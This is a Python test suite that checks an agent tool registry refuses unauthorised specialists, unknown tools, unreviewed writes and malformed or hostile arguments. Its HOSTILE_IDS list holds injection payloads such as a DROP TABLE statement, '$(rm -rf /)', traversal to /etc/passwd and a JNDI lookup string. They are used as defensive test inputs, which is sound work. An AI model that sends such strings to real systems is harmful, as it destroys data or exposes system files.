"""The agent tool-security suite (S10, design §13.2), GENERATED from the tool
registry: every tool registered today -- and every tool added later -- is
probed by every specialist it is not allowed to, with malformed, oversized
and injection-shaped arguments, and as a write the registry must refuse.

No database and no model: every probe here must be refused by the registry
before a tool runs (`ToolEnv` is a stub that fails loudly if touched). That
refused calls never write is proven against Postgres in
tests/integration/agents/runtime/test_tool_security.py."""

from __future__ import annotations

import asyncio
from typing import Any

import pytest

from fdi.modules.agents.domain.runtime import WriteClass
from fdi.modules.agents.tools.registry import (
    ANALYTICS,
    COMPARISON,
    EXTRACTION,
    REPORTING,
    RESEARCH,
    VERIFICATION,
    RegisteredTool,
    ToolEnv,
    ToolRegistry,
    _Args,
    research_registry,
)
from fdi.modules.research.tools.specialists import agent_registry

REGISTRY = agent_registry()
TOOLS = sorted(REGISTRY.tools.values(), key=lambda t: t.name)
SPECIALISTS = (RESEARCH, VERIFICATION, EXTRACTION, ANALYTICS, COMPARISON, REPORTING)

# The writes agents may make, each reviewed (ADR-0013). A new write tool
# fails this suite until it is reviewed and added here.
REVIEWED_WRITES = {
    "add_extraction_field": WriteClass.CONTROLLED_WRITE,
    "run_extraction": WriteClass.CONTROLLED_WRITE,
    "save_research_report": WriteClass.CONTROLLED_WRITE,
}

# A fixed adversarial corpus for identifier-shaped arguments: SQL, shell,
# path traversal, template and scope-widening shapes. Every pattern-
# constrained string argument must refuse every one.
HOSTILE_IDS = (
    "1' OR '1'='1", "x; DROP TABLE agent_run;--", "$(rm -rf /)", "`id`", "../../etc/passwd",
    "..\\..\\windows\\system32", "%2e%2e%2f", "{{7*7}}", "${jndi:ldap://x}", "*", "%",
    "a" * 65, "", "id\nother", "id\x00", "user@other-invitee",
)
OVERSIZED = "x" * 20_000


class _Untouchable:
    """A ToolEnv part that must never be reached by a refused call."""

    def __getattr__(self, name: str) -> Any:
        raise AssertionError(f"a refused tool call touched the environment ({name})")


ENV = ToolEnv(session=_Untouchable(), store=_Untouchable())  # type: ignore[arg-type]


def _call(registry: ToolRegistry, specialist: str, tool: str, args: dict[str, object]
          ) -> dict[str, object]:
    return asyncio.run(registry.call(specialist, tool, args, ENV)).result


def _properties(tool: RegisteredTool) -> dict[str, dict[str, Any]]:
    return dict(tool.args.model_json_schema().get("properties", {}))


def _string_fields(tool: RegisteredTool, key: str) -> list[str]:
    """Top-level string arguments carrying `key` (pattern / maxLength),
    directly or inside an Optional / list."""
    out = []
    for name, prop in _properties(tool).items():
        options = prop.get("anyOf", [prop])
        for o in options:
            target = o.get("items", o) if o.get("type") == "array" else o
            if target.get("type") == "string" and key in target:
                out.append(name)
                break
    return out


def test_the_registry_is_what_this_suite_covers() -> None:
    assert len(TOOLS) >= 15
    assert all(t.allowed for t in TOOLS), "a tool no specialist may call is dead code"
    assert {s for t in TOOLS for s in t.allowed} <= set(SPECIALISTS)


@pytest.mark.parametrize("tool", TOOLS, ids=lambda t: t.name)
def test_every_specialist_not_allowed_a_tool_is_refused_it(tool: RegisteredTool) -> None:
    for specialist in (*SPECIALISTS, "supervisor", "attacker"):
        if specialist in tool.allowed:
            continue
        result = _call(REGISTRY, specialist, tool.name, {})
        assert "is not available to the" in str(result.get("error")), (specialist, result)


def test_an_unknown_tool_is_refused() -> None:
    for name in ("delete_everything", "execute_sql", "", "run_extraction "):
        assert "unknown tool" in str(_call(REGISTRY, RESEARCH, name, {}).get("error"))


@pytest.mark.parametrize("tool", TOOLS, ids=lambda t: t.name)
def test_unexpected_arguments_are_refused(tool: RegisteredTool) -> None:
    specialist = sorted(tool.allowed)[0]
    for extra in ({"__proto__": 1}, {"user_id": "someone-else"}, {"sql": "SELECT 1"},
                  {"_malformed_json": "{not json"}):
        result = _call(REGISTRY, specialist, tool.name, extra)
        assert str(result.get("error", "")).startswith("invalid arguments"), (extra, result)


@pytest.mark.parametrize("tool", TOOLS, ids=lambda t: t.name)
def test_identifier_arguments_refuse_the_hostile_corpus(tool: RegisteredTool) -> None:
    specialist = sorted(tool.allowed)[0]
    for field in _string_fields(tool, "pattern"):
        prop = _properties(tool)[field]
        is_list = any(o.get("type") == "array" for o in prop.get("anyOf", [prop]))
        for hostile in HOSTILE_IDS:
            value: object = [hostile] if is_list else hostile
            result = _call(REGISTRY, specialist, tool.name, {field: value})
            assert str(result.get("error", "")).startswith("invalid arguments"), \
                (field, hostile, result)


@pytest.mark.parametrize("tool", TOOLS, ids=lambda t: t.name)
def test_oversized_strings_are_refused(tool: RegisteredTool) -> None:
    specialist = sorted(tool.allowed)[0]
    for field in _string_fields(tool, "maxLength") + _string_fields(tool, "pattern"):
        result = _call(REGISTRY, specialist, tool.name, {field: OVERSIZED})
        assert str(result.get("error", "")).startswith("invalid arguments"), (field, result)


@pytest.mark.parametrize("tool", TOOLS, ids=lambda t: t.name)
def test_wrongly_typed_arguments_are_refused(tool: RegisteredTool) -> None:
    specialist = sorted(tool.allowed)[0]
    for field, prop in _properties(tool).items():
        types = {o.get("type") for o in prop.get("anyOf", [prop])}
        bad: object = {"$ne": None} if "object" not in types else 12345
        result = _call(REGISTRY, specialist, tool.name, {field: bad})
        assert str(result.get("error", "")).startswith("invalid arguments"), (field, result)


def test_every_write_tool_is_a_reviewed_write() -> None:
    writes = {t.name: t.write_class for t in TOOLS if t.write_class is not WriteClass.READ_ONLY}
    assert writes == REVIEWED_WRITES, "review the new write (ADR-0013) and list it here"
    for name in writes:
        assert REGISTRY.tools[name].allowed <= {EXTRACTION, REPORTING}


def test_a_read_only_registry_refuses_every_write() -> None:
    read_only = research_registry()
    for tool in TOOLS:
        if tool.write_class is not WriteClass.READ_ONLY:
            read_only.register(tool)
            specialist = sorted(tool.allowed)[0]
            result = _call(read_only, specialist, tool.name, {})
            assert "agents may only read" in str(result.get("error")), (tool.name, result)
    assert all(t.write_class is WriteClass.READ_ONLY
               for s in SPECIALISTS for t in read_only.for_specialist(s))


def test_a_consequential_write_without_an_approval_is_refused_not_made() -> None:
    made: list[object] = []

    async def run(args: object, env: ToolEnv) -> Any:
        made.append(args)
        raise AssertionError("ran without an Approval")

    reg = ToolRegistry(allow_writes=True)
    reg.register(RegisteredTool("wire_money", "x", _Args, WriteClass.CONSEQUENTIAL_WRITE,
                                frozenset({RESEARCH}), run))
    result = _call(reg, RESEARCH, "wire_money", {})
    assert "needs the Invitee's Approval" in str(result.get("error")) and not made


def test_tools_a_specialist_is_shown_are_exactly_those_it_may_call() -> None:
    for specialist in SPECIALISTS:
        shown = {s["function"]["name"] for s in REGISTRY.schemas_for(specialist)}  # type: ignore[index]
        assert shown == {t.name for t in TOOLS if specialist in t.allowed}
